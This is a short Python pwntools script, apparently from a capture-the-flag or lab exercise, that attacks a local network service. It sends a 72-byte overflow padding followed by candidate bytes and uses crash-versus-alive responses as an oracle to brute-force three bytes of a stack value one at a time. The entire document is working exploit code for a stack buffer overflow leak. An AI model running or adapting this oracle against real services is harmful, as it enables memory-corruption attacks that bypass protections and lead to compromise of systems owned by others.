#!/usr/bin/env python3
# Synchronous oracle via recvuntil on the exact prompt. No timing guesswork.
from pwn import *
context.log_level="error"
H,P,OFF="127.0.0.1",4243,72
PROMPT=b"gotten into: "
RECV=b"Input received"
def oracle(suffix):
    try: r=remote(H,P)
    except: return "NOCONN"
    try:
        r.recvuntil(PROMPT, timeout=3)
        r.send(b"A"*OFF+suffix)
        r.recvuntil(RECV, timeout=3)        # service always prints this first
        r.recvuntil(PROMPT, timeout=3)      # prompt reappears only if loop alive
        return "ALIVE"
    except EOFError:  return "CRASH"
    except PwnlibException: return "HANG"
    except Exception as e: return "ERR"
    finally:
        try: r.close()
        except: pass
# sanity: b2 must be uniquely 0xf9 ; also map low bytes freshly
print("=== b0 scan (expect only 0x00) [00? ] ==="); sys.stdout.flush()
a=[hex(X) for X in range(256) if oracle(bytes([X]))=="ALIVE"]; print("b0:",a); sys.stdout.flush()
print("=== b1 scan over [00,X] ==="); sys.stdout.flush()
a=[hex(X) for X in range(256) if oracle(b"\x00"+bytes([X]))=="ALIVE"]; print("b1:",a); sys.stdout.flush()
print("=== b2 scan over [00,cd,X] ==="); sys.stdout.flush()
a=[hex(X) for X in range(256) if oracle(b"\x00\xcd"+bytes([X]))=="ALIVE"]; print("b2:",a); sys.stdout.flush()
